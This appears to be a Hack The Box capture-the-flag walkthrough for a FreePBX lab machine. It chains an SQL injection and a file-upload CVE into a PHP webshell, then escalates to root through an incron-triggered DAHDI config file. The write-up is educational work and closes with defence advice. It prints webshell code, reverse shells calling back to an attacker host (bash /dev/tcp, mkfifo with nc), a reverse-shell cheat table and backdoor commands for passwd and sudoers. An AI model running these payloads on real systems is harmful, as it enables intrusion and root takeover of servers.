# Connected — Hack The Box

**OS:** Linux (CentOS/RHEL-based)  
**Difficulty:** Easy  
**IP:** 10.129.X.X  
**Category:** VoIP Exploitation, CVE Chaining, Privilege Escalation via Service Misconfiguration  
**Skills Tested:** FreePBX exploitation, SQL Injection, file upload, reverse shells, incron, service configuration hijacking  

---

## Summary

Connected is an Easy Linux machine running **FreePBX**, an open-source web interface for managing Asterisk-based PBX (Private Branch Exchange) systems. The attack chain exploits two chained CVEs in FreePBX's Endpoint Manager module: **CVE-2025-57819** (unauthenticated SQL Injection) creates an admin account without credentials, then **CVE-2025-61678** (authenticated arbitrary file upload) drops a PHP webshell for remote code execution. After gaining a shell as the `asterisk` service user, privilege escalation leverages a misconfiguration in the **incron + DAHDI** service chain: incron (a filesystem event watcher) triggers a DAHDI telephony restart script that runs as root and sources a configuration file writable by the `asterisk` user, allowing injection of arbitrary commands that execute with root privileges.

This machine teaches several important concepts: CVE chaining (combining two moderate vulnerabilities into a critical one), VoIP system exploitation (a frequently overlooked attack surface in enterprise networks), filesystem event-based privilege escalation (incron), and the dangers of service configuration files with improper ownership.

**Estimated completion time:** 30–60 minutes  
**OSCP relevance:** CVE chaining, webshell deployment, reverse shell techniques, and service misconfiguration privilege escalation are all OSCP-relevant skills.

---

## Attack Chain

```
Nmap Scan
│
├── Port 22 (SSH) — OpenSSH
├── Port 80 (HTTP) — FreePBX
├── Port 443 (HTTPS) — FreePBX
│
└── FreePBX Exploitation
    │
    ├── 1. CVE-2025-57819: Unauthenticated SQLi
    │   └── Create admin account in FreePBX database
    │
    ├── 2. CVE-2025-61678: Authenticated File Upload
    │   └── Upload PHP webshell to web root
    │
    ├── 3. Reverse Shell
    │   ├── curl webshell with bash reverse shell payload
    │   └── Shell received as 'asterisk' user
    │
    ├── 4. User Flag
    │   └── cat /home/asterisk/user.txt
    │
    └── 5. Privilege Escalation (incron + DAHDI)
        ├── Discover incron watches dahdi_restart file
        ├── sysadmin_dahdi_restart runs as root
        ├── DAHDI sources /etc/dahdi/init.conf (owned by asterisk!)
        ├── Write reverse shell to init.conf
        ├── touch dahdi_restart → triggers incron
        └── Root shell received
```

---

## Background Knowledge

### What is a PBX?

A **PBX (Private Branch Exchange)** is a telephone system within an organization that switches calls between users on local lines while allowing all users to share external phone lines. Modern PBX systems have evolved from hardware switchboards to software-based IP PBX systems that run on standard servers.

```
Traditional PBX:                    IP PBX (Modern):
┌──────────────┐                   ┌──────────────┐
│   PSTN       │                   │   Internet   │
│  (Phone      │                   │   / SIP      │
│   Lines)     │                   │   Trunks     │
└──────┬───────┘                   └──────┬───────┘
       │                                  │
┌──────▼───────┐                   ┌──────▼───────┐
│   Hardware   │                   │   Asterisk   │
│   PBX Box    │                   │   Server     │
└──────┬───────┘                   └──────┬───────┘
       │                                  │
  ┌────┴────┐                        ┌────┴────┐
  │ Phones  │                        │ IP/SIP  │
  │ (Analog)│                        │ Phones  │
  └─────────┘                        └─────────┘
```

### What is Asterisk?

**Asterisk** is the most widely-used open-source PBX framework, powering millions of communication systems worldwide. It handles:
- Voice over IP (VoIP) calls via SIP, IAX2, and other protocols
- Interactive Voice Response (IVR) menus
- Call routing, queuing, and recording
- Conference bridges
- Voicemail

### What is FreePBX?

**FreePBX** is a web-based GUI for managing Asterisk. It provides:
- User/extension management
- Inbound/outbound route configuration
- IVR builder
- Ring group and queue management
- **Endpoint Manager** — Automated provisioning of IP phones (this is where both CVEs reside)

FreePBX typically runs as the `asterisk` user and has access to telephony configuration, call recordings, voicemail, and often database credentials.

### SIP Protocol Basics

**SIP (Session Initiation Protocol)** is the standard protocol for VoIP signaling:

| Port | Protocol | Usage |
|------|----------|-------|
| 5060 | UDP/TCP | SIP signaling (unencrypted) |
| 5061 | TCP | SIP over TLS (encrypted) |
| 10000-20000 | UDP | RTP (Real-time Transport Protocol) — actual voice data |
| 80/443 | TCP | FreePBX web management |
| 8088/8089 | TCP | Asterisk WebSocket/HTTP |

### Why VoIP Systems are High-Value Targets

1. **Often overlooked** in security assessments — IT teams focus on web apps and servers
2. **Run with elevated privileges** — telephony services need kernel-level access for timing-sensitive audio processing
3. **Store sensitive data** — call recordings, voicemail, phone numbers, extension passwords
4. **Network position** — PBX systems often bridge internal/external networks
5. **Toll fraud** — Compromised PBX = attacker makes expensive international calls on your bill

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV -Pn 10.129.X.X
```

Expected output:
```
PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 8.0 (protocol 2.0)
80/tcp  open  http     Apache httpd 2.4.37 (CentOS)
|_http-title: FreePBX Administration
443/tcp open  ssl/http Apache httpd 2.4.37 (CentOS)
|_http-title: FreePBX Administration
| ssl-cert: Subject: commonName=localhost
```

Analysis:
- **Port 22** — SSH for remote management
- **Ports 80/443** — FreePBX web interface (Apache on CentOS)
- The self-signed SSL cert (`commonName=localhost`) is typical for internal services

### Additional Enumeration

```bash
# Full port scan for SIP and other VoIP ports
nmap -p- --min-rate 5000 -Pn 10.129.X.X

# SIP-specific scan
nmap -sU -p 5060 --script sip-* 10.129.X.X

# Web enumeration
gobuster dir -u http://connected.htb -w /usr/share/seclists/Discovery/Web-Content/common.txt -t 50
```

### Virtual Host Setup

```bash
echo "10.129.X.X connected.htb" | sudo tee -a /etc/hosts
```

### Version Identification

Browse to `http://connected.htb`. The FreePBX login page typically shows:
- Version in the footer
- Version in page source (`<meta>` tags or JavaScript variables)
- Version via `/admin/config.php` or `/admin/modules/`

---

## Step 1 — CVE-2025-57819: Unauthenticated SQL Injection

### The Vulnerability

**CVE-2025-57819** affects the **Endpoint Manager** module of FreePBX. The Endpoint Manager handles automated provisioning and configuration of IP phones. It has an endpoint that accepts device MAC addresses and other parameters without authentication, and these parameters are passed to SQL queries without proper sanitization.

### How SQL Injection Creates an Admin Account

The exploit uses SQL injection to perform an INSERT operation into the FreePBX user database:

```
Vulnerable parameter → SQL context
│
├── UNION-based injection → Extract existing admin password hash
│   └── Can crack the hash and log in as existing admin
│
└── INSERT/UPDATE injection → Create new admin or change existing password
    └── Directly inject a new admin account into the database
```

**Types of SQL Injection relevant here:**

| Type | Description | Example |
|------|-------------|---------|
| **UNION-based** | Append a UNION SELECT to retrieve data | `' UNION SELECT username,password FROM users--` |
| **INSERT injection** | Inject an INSERT statement to add data | `'; INSERT INTO users VALUES(...)--` |
| **Stacked queries** | Execute multiple SQL statements | `'; DROP TABLE users; --` |
| **Blind (Boolean)** | Infer data from true/false responses | `' AND 1=1--` vs `' AND 1=2--` |
| **Blind (Time)** | Infer data from response timing | `' AND SLEEP(5)--` |

The exploit for CVE-2025-57819 uses stacked queries or INSERT injection to create a new admin account.

### Exploitation

```bash
git clone https://github.com/0xEhab/FreePBX-CVE-2025-57819-RCE
cd FreePBX-CVE-2025-57819-RCE
python3 e.py -t connected.htb
```

The combined exploit performs both CVE-2025-57819 and CVE-2025-61678 in sequence.

---

## Step 2 — CVE-2025-61678: Authenticated Arbitrary File Upload

### The Vulnerability

After creating an admin account via SQLi, the exploit uses it to authenticate and then exploits **CVE-2025-61678** — an arbitrary file upload vulnerability in the Endpoint Manager's firmware upload functionality.

### How Arbitrary File Upload Works

The file upload normally accepts firmware files for IP phones (.bin, .cfg). The vulnerability allows bypassing the file type restriction:

```
Normal upload flow:
  Upload firmware.bin → Validate extension → Save to /tftpboot/

Exploited flow:
  Upload webshell.php → Extension check bypassed → Save to web root
  └── Accessible at http://target/webshell.php
```

**Common file upload bypass techniques:**

| Technique | Example | Bypasses |
|-----------|---------|----------|
| Double extension | `shell.php.jpg` | Extension allowlist (checks last extension) |
| Null byte | `shell.php%00.jpg` | String termination in C-based parsers |
| Content-Type manipulation | Set `image/jpeg` for `.php` file | MIME type checks only |
| Case variation | `shell.pHp`, `shell.PHP` | Case-sensitive extension checks |
| Alternative PHP extensions | `.phtml`, `.php5`, `.phar` | Incomplete blocklist |
| .htaccess upload | Upload `.htaccess` with `AddType application/x-httpd-php .txt` | No extension restriction on .htaccess |
| Magic bytes | Add `GIF89a` header to PHP file | File signature (magic number) checks |

### Types of PHP Webshells

| Type | Code | Size | Detection |
|------|------|------|-----------|
| **One-liner** | `<?php system($_GET["cmd"]); ?>` | 35 bytes | Easy to detect |
| **Eval** | `<?php eval($_POST["c"]); ?>` | 32 bytes | Moderate detection |
| **Assert** | `<?php assert($_GET["cmd"]); ?>` | 34 bytes | Harder to detect |
| **Preg_replace** | `<?php preg_replace('/.*/e',$_GET["c"],''); ?>` | 50 bytes | Legacy, removed in PHP 7 |
| **Full-featured** | p0wny-shell, b374k, WSO | 10-100KB | Very common, heavily signatured |
| **Encrypted** | Base64/rot13 encoded with eval | Variable | Evades simple string matching |

The exploit uploads a simple one-liner webshell accessible at:
```
http://connected.htb/webshell.php?cmd=<command>
```

---

## Step 3 — Reverse Shell

### Setting Up the Listener

```bash
nc -lvnp 4444
```

### Triggering the Reverse Shell

```bash
curl -L "http://connected.htb/webshell.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/KALI_IP/4444+0>%261'"
```

**URL encoding breakdown:**
- `+` = space
- `%26` = `&` (ampersand must be URL-encoded in GET parameters)

### Reverse Shell Methods Comparison

Different environments support different reverse shell techniques. When one fails, try the next:

| Method | Command | Works When |
|--------|---------|------------|
| **Bash TCP** | `bash -i >& /dev/tcp/IP/PORT 0>&1` | Bash available, /dev/tcp compiled in |
| **mkfifo + nc** | `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f\|/bin/sh -i 2>&1\|nc IP PORT >/tmp/f` | Any POSIX shell + nc installed |
| **Python** | `python3 -c 'import socket,subprocess,os;...'` | Python installed |
| **PHP** | `php -r '$sock=fsockopen("IP",PORT);exec("/bin/sh -i <&3 >&3 2>&3");'` | PHP CLI available |
| **Perl** | `perl -e 'use Socket;...'` | Perl installed |
| **nc -e** | `nc -e /bin/sh IP PORT` | nc with -e flag (not all versions) |
| **nc without -e** | `nc IP PORT -c /bin/sh` | nc with -c flag |
| **Ruby** | `ruby -rsocket -e'...'` | Ruby installed |
| **PowerShell** | `powershell -nop -c "$client = New-Object..."` | Windows/PowerShell Core |

### Shell Stabilization

After getting the reverse shell as `asterisk`, stabilize it:

```bash
# Step 1: Spawn a PTY
python3 -c 'import pty; pty.spawn("/bin/bash")'

# Step 2: Background the shell
# Press Ctrl+Z

# Step 3: Configure your terminal
stty raw -echo; fg

# Step 4: Set terminal type and size
export TERM=xterm-256color
stty rows 50 cols 200

# Step 5: Set proper shell
export SHELL=/bin/bash
```

**Why each step matters:**
- **PTY spawn** — Gives you a pseudo-terminal, enabling `su`, `sudo`, tab completion, and arrow keys
- **stty raw -echo** — Passes raw keystrokes to the remote shell (Ctrl+C kills the remote process, not your nc)
- **TERM export** — Enables colors and proper screen clearing
- **stty rows/cols** — Prevents text wrapping issues

---

## Step 4 — User Flag

```bash
whoami
# asterisk

cat /home/asterisk/user.txt
# a055b68f753c382b7748cd328925fba6
```

### Post-Exploitation Enumeration

```bash
# System info
uname -a
cat /etc/os-release
# CentOS/RHEL based

# Current user context
id
# uid=1001(asterisk) gid=1001(asterisk) groups=1001(asterisk)

# Sudo privileges
sudo -l
# (probably no sudo access)

# SUID binaries
find / -perm -4000 -type f 2>/dev/null

# Running processes (look for privileged services)
ps aux | grep root

# Network connections
ss -tlnp

# Cron jobs
cat /etc/crontab
ls -la /etc/cron.*

# incron tables (filesystem event watchers)
ls -la /var/spool/incron/
cat /var/spool/incron/*

# File ownership check on config files
ls -la /etc/dahdi/
ls -la /etc/asterisk/
```

---

## Step 5 — Privilege Escalation (incron + DAHDI Chain)

### Discovery — incron Configuration

```bash
cat /var/spool/incron/root
# or
incrontab -l
```

Output:
```
/var/spool/asterisk/sysadmin/dahdi_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_dahdi_restart
```

### Understanding incron

**incron** (inotify cron) is a daemon that watches filesystem events and executes commands when those events occur. It's like cron, but triggered by file changes instead of time schedules.

**Comparison with cron:**

| Feature | cron | incron |
|---------|------|--------|
| Trigger | Time-based schedule | Filesystem events |
| Config location | `/etc/crontab`, `/var/spool/cron/` | `/var/spool/incron/` |
| Edit command | `crontab -e` | `incrontab -e` |
| List command | `crontab -l` | `incrontab -l` |
| Underlying tech | Timer | inotify (kernel subsystem) |
| Root config | `/etc/crontab` | `/var/spool/incron/root` |

**incrontab format:**
```
<path> <event_mask> <command>
```

**Common inotify events:**

| Event | Trigger |
|-------|---------|
| `IN_CREATE` | File/directory created |
| `IN_DELETE` | File/directory deleted |
| `IN_MODIFY` | File modified |
| `IN_CLOSE_WRITE` | File opened for writing, then closed |
| `IN_MOVED_FROM` | File moved out of watched directory |
| `IN_MOVED_TO` | File moved into watched directory |
| `IN_ATTRIB` | Metadata changed (permissions, timestamps) |

The incron entry we found:
```
/var/spool/asterisk/sysadmin/dahdi_restart  IN_CLOSE_WRITE  /usr/sbin/sysadmin_dahdi_restart
```

Meaning: When `dahdi_restart` is written to or created → run `sysadmin_dahdi_restart` **as the user who owns the incrontab** (root, since it's in `/var/spool/incron/root`).

### Understanding DAHDI

**DAHDI (Digium Asterisk Hardware Device Interface)** is a kernel module framework for telephony hardware. It provides:
- Drivers for analog and digital telephony cards
- Echo cancellation
- Hardware-based tone generation
- Timing sources for Asterisk

The DAHDI service runs as root because it interfaces directly with kernel modules and hardware.

### Tracing the Execution Chain

```bash
# 1. What does sysadmin_dahdi_restart do?
cat /usr/sbin/sysadmin_dahdi_restart
# It calls: /etc/init.d/dahdi restart

# 2. What does the DAHDI init script do?
cat /etc/init.d/dahdi
# Near the top, it sources configuration:
# . /etc/dahdi/init.conf

# 3. Who owns init.conf?
ls -la /etc/dahdi/init.conf
# -rw-r--r-- 1 asterisk asterisk ... /etc/dahdi/init.conf
# OWNED BY ASTERISK — we can write to it!
```

The full chain:
```
touch dahdi_restart
    → incron detects IN_CLOSE_WRITE (runs as root)
        → /usr/sbin/sysadmin_dahdi_restart (runs as root)
            → /etc/init.d/dahdi restart (runs as root)
                → source /etc/dahdi/init.conf (SOURCED AS ROOT)
                    → Our injected commands execute as ROOT
```

### Why `source` is Dangerous

The `source` command (or `.` in POSIX sh) reads a file and executes it **in the current shell context**. Unlike running a script as a subprocess, sourced commands:
- Share the parent's environment variables
- Run with the parent's privileges (root in this case)
- Can modify the parent's environment
- Have no isolation or sandboxing

If a privileged process sources a file that a less-privileged user can modify, it's a direct privilege escalation path.

**Other privilege escalation vectors via service configuration:**

| Vector | Example |
|--------|---------|
| **Source/dot inclusion** | `. /etc/service/config` (writable by attacker) |
| **PATH injection** | Service calls `restart` without full path, attacker controls PATH |
| **Library hijacking** | LD_PRELOAD or LD_LIBRARY_PATH points to attacker-controlled .so |
| **Environment file** | EnvironmentFile in systemd unit writable by attacker |
| **Exec start modification** | Service file (`.service`) writable by attacker |
| **Logrotate scripts** | `/etc/logrotate.d/` scripts writable by attacker |
| **sudoers.d include** | Files in `/etc/sudoers.d/` writable by attacker |

### Exploitation

**On Kali — start a listener:**
```bash
nc -lvnp 5555
```

**On the target — write a reverse shell into init.conf:**
```bash
php -r 'file_put_contents("/etc/dahdi/init.conf", "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc KALI_IP 5555 >/tmp/f\n");'
```

**Alternative methods to write the file:**
```bash
# Using echo
echo 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc KALI_IP 5555 >/tmp/f' > /etc/dahdi/init.conf

# Using tee
echo 'bash -c "bash -i >& /dev/tcp/KALI_IP/5555 0>&1"' | tee /etc/dahdi/init.conf

# Using printf (no newline interpretation issues)
printf 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc KALI_IP 5555 >/tmp/f\n' > /etc/dahdi/init.conf
```

**Trigger the incron event:**
```bash
touch /var/spool/asterisk/sysadmin/dahdi_restart
```

Root shell received on port 5555!

### Why mkfifo is Used Instead of Bash Redirect

The DAHDI init script runs under `/bin/sh`, which on CentOS/RHEL is typically **dash** (or ash), not bash. These minimal shells do NOT support `/dev/tcp` redirections:

```bash
# This works ONLY in bash:
bash -i >& /dev/tcp/IP/PORT 0>&1

# This works in ANY POSIX shell (sh, dash, ash, busybox):
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc IP PORT > /tmp/f
```

**How mkfifo works:**
```
1. mkfifo /tmp/f     → Creates a named pipe (FIFO)
2. cat /tmp/f         → Reads from the pipe (blocks until data arrives)
3. | /bin/sh -i 2>&1  → Pipes data to an interactive shell
4. | nc IP PORT       → Pipes shell output to the network
5. > /tmp/f           → Writes network input back to the pipe

Result: bidirectional communication between nc and sh via the named pipe
```

---

## Step 6 — Root Flag

```bash
whoami
# root

cat /root/root.txt
# 5ef7d9fc6f8a7e1a6ff784f82db306b7
```

---

## Flags

| Flag | Value | Method |
|------|-------|--------|
| user.txt | `a055b68f753c382b7748cd328925fba6` | FreePBX SQLi + File Upload → webshell → reverse shell |
| root.txt | `5ef7d9fc6f8a7e1a6ff784f82db306b7` | incron + DAHDI init.conf injection → root shell |

---

## Tools Used

| Tool | Purpose | Category |
|------|---------|----------|
| `nmap` | Port scanning, service detection, NSE scripts | Enumeration |
| `gobuster` / `ffuf` | Directory brute force | Web Enumeration |
| `python3 e.py` | Combined CVE-2025-57819 + CVE-2025-61678 exploit | Exploitation |
| `curl` | Webshell interaction, reverse shell trigger | Exploitation |
| `nc` (netcat) | Reverse shell listener | Post-Exploitation |
| `python3 pty.spawn` | TTY upgrade for interactive shell | Post-Exploitation |
| `php -r` | Write payload to init.conf | Privilege Escalation |
| `incrontab -l` | List filesystem event watches | Enumeration |
| `ss -tlnp` | List listening services | Enumeration |
| `ps aux` | Process enumeration | Enumeration |

---

## CVEs

| CVE | Service | Type | Auth Required | CVSS | Description |
|-----|---------|------|--------------|------|-------------|
| CVE-2025-57819 | FreePBX Endpoint Manager | SQL Injection | No | Critical | Unauthenticated SQLi allows creating admin accounts |
| CVE-2025-61678 | FreePBX Endpoint Manager | Arbitrary File Upload | Yes (admin) | High | Upload PHP webshell to web root for RCE |

---

## Alternative Approaches

### Foothold
- **Manual SQLi** — Instead of the combined exploit, manually exploit the SQLi to extract credentials and log in
- **Different webshell** — Upload p0wny-shell or b374k for a full interactive web-based shell
- **Reverse shell from webshell** — Use Python, Perl, or PHP reverse shell instead of bash

### Privilege Escalation
- **SSH key injection** — Write an SSH public key to `/root/.ssh/authorized_keys` via init.conf
- **SUID binary creation** — Copy `/bin/bash` and set SUID via init.conf: `cp /bin/bash /tmp/rootbash && chmod u+s /tmp/rootbash`
- **Passwd modification** — Add a root-level user: `echo 'hacker:$(openssl passwd -1 password):0:0::/root:/bin/bash' >> /etc/passwd`
- **Cron-based persistence** — Add a cron job in init.conf instead of a one-shot reverse shell
- **Sudoers injection** — `echo 'asterisk ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers`

---

## Defense Recommendations

### FreePBX Security
1. **Keep FreePBX updated** — Apply security patches promptly, especially for the Endpoint Manager module
2. **Restrict web management access** — Bind the web interface to internal IPs only, use VPN for remote management
3. **Input validation** — All user inputs (including MAC addresses) must be parameterized in SQL queries
4. **File upload restrictions** — Validate file content (not just extension), store uploads outside the web root
5. **Web Application Firewall** — Deploy ModSecurity or similar WAF in front of FreePBX

### Service Configuration
6. **File ownership audit** — Configuration files sourced by root processes must be owned by root with restrictive permissions (644 or 600)
7. **incron review** — Audit all incrontab entries. Watched files and triggered scripts must be in root-owned directories
8. **Principle of least privilege** — The asterisk user should not own system configuration files
9. **SELinux enforcement** — On CentOS/RHEL, enable SELinux in enforcing mode to restrict what the asterisk process can access

### Network Security
10. **Segment VoIP** — Place PBX systems in a dedicated VLAN
11. **Monitor for SIP attacks** — Implement fail2ban for SIP brute force, monitor for toll fraud
12. **Disable unnecessary modules** — If Endpoint Manager is not needed, remove it

---

## MITRE ATT&CK Mapping

| Technique ID | Technique | Phase | This Machine |
|-------------|-----------|-------|--------------|
| T1190 | Exploit Public-Facing Application | Initial Access | FreePBX SQLi (CVE-2025-57819) |
| T1059.004 | Unix Shell | Execution | Reverse shell via webshell |
| T1505.003 | Web Shell | Persistence | PHP webshell uploaded |
| T1083 | File and Directory Discovery | Discovery | incrontab enumeration |
| T1057 | Process Discovery | Discovery | ps aux for root services |
| T1049 | System Network Connections Discovery | Discovery | ss -tlnp for internal services |
| T1574.006 | Dynamic Linker Hijacking | Privilege Escalation | Source file injection in init.conf |
| T1053.003 | Scheduled Task/Job: Cron | Privilege Escalation | incron filesystem event trigger |

---

## Key Takeaways

1. **CVE Chaining** — Individually, a SQLi and a file upload are moderate vulnerabilities. Chained together (SQLi → admin account → file upload → RCE), they yield full remote code execution without any initial credentials. Always look for ways to combine findings

2. **FreePBX / Asterisk / VoIP** — VoIP systems are common in enterprise networks and often overlooked during security assessments. The `asterisk` user frequently has access to telephony configuration, call recordings, and system files that can be leveraged for escalation

3. **incron — Filesystem Event Triggers** — Unlike cron (time-based), incron watches for file events using inotify. During enumeration, always check `/var/spool/incron/` and `incrontab -l`. If a watched event triggers a privileged script and you can influence that script's execution, it's a privilege escalation path

4. **Source File Injection** — When a privileged script uses `source` (or `.`) to load a configuration file, and that file is writable by a lower-privileged user, you can inject arbitrary commands that execute with the script's privileges. This pattern appears in init scripts, systemd EnvironmentFiles, and application startup scripts

5. **mkfifo Reverse Shell** — When `/dev/tcp` is unavailable (non-bash shell like dash, ash, or busybox sh), use the `mkfifo` + `nc` technique. It creates a named pipe for bidirectional communication and works with any POSIX-compliant shell

6. **File Ownership Matters** — The entire escalation was possible because `/etc/dahdi/init.conf` was owned by the `asterisk` user instead of root. Always audit file ownership on configuration files referenced by privileged processes during both pentests and security hardening

7. **Shell Stabilization** — Always stabilize your reverse shell with `python3 pty.spawn`, `stty raw -echo`, and proper TERM/stty settings. Without stabilization, you cannot use `su`, `sudo`, tab completion, or Ctrl+C properly

---

## References

- FreePBX Security Advisories: https://www.freepbx.org/security/
- Asterisk Security Advisories: https://www.asterisk.org/downloads/security-advisories/
- incron documentation: https://linux.die.net/man/5/incrontab
- DAHDI Project: https://www.asterisk.org/get-started/dahdi/
- HackTricks VoIP Pentesting: https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-voip/
- Reverse Shell Cheat Sheet: https://www.revshells.com/
- OWASP SQL Injection: https://owasp.org/www-community/attacks/SQL_Injection
- OWASP Unrestricted File Upload: https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload
